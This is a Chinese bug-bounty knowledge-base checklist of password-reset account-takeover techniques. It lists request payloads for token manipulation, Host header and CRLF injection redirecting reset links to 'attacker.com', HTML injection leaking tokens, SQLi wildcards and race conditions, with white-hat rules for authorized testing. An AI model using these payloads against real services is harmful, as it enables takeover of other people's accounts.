# 密码重置/账户接管检查清单 (kb/password-reset-ato.md)

> 源:《Reset Password Checklist》(omer hesham 公开 bounty 资料,含 HubSpot 全接管案例链接)。
> 密码重置流程是 ATO(Account Takeover)的最短路径 — 与 kb/2fa-bypass.md 并列的
> 高价值清单。⭐ 白帽纪律:全部技巧只在**自有测试账号**间操作;发到受害者的任何
> 邮件/请求必须可控且无害。

## 令牌操纵类
| 技巧 | 请求示例 |
| --- | --- |
| 用自己的 token 提交受害者邮箱 | `email=victim@gmail.com&token=$YOUR-TOKEN$` |
| 移除 token 参数 | `?email=...&token=` |
| token 置 0/超长值/Null | `token=0000000000` / `token=1000000` |
| 旧 token 数组重放 | `token=[old1,old2]` |
| 单字符修改(首/尾) | 测试 token 校验是否逐位 |
| 跨域令牌复用 | 同一 reset 机制的多个域名互相通用 token |

## Host/Header 注入类
- **Host Header 注入**:`Host: attacker.com` → 重置链接发到攻击者域
- Host 头 HTML 注入:`Host: attacker">.com`
- **Referer 泄露 token**:重置后的页面把 token 带进了 Referer
- CRLF 注入:`?0a%0dHost:attacker.tld`(x-host / true-client-ip / x-forwarded 变体)

## 邮件注入类
- HTML 注入进邮件内容(参数/cookie)→ 注入 `<img>` 泄露 token
- Unicode 字符伪装邮箱地址
- 同名不同 TLD 注册(`.eu`/`.net`)看是否撞库
- **邀请+设密组合**:邀请公司邮箱进组织时附加 `"password"` / `"pass"` 参数
  (公司邮箱可从 GitHub 成员页/hunter.io 找 — 这是 OSINT 合法面)

## 其他
- SQLi 通配(`%`/`*`)绕过 token 查询
- 改请求方法(GET/PUT/POST)与 Content-Type(xml↔json)
- 响应篡改(同 kb/2fa-bypass.md)
- 竞态条件(同 kb/vuln-gotchas.md Race 行:证据是最终状态不是响应码)

## 报告标准
- ATO 类声称必须有**完整接管 PoC**(登录进受害者流程)— 与 kb/vuln-gotchas.md
  Auth Bypass 行一致;"只差一步"不算接管
- Host 注入类需证明重置邮件真的到达攻击者可控域(收件截图/日志)
- 所有测试对象是自建账号;真实用户邮箱只做存在性 OSINT,不发真实重置邮件
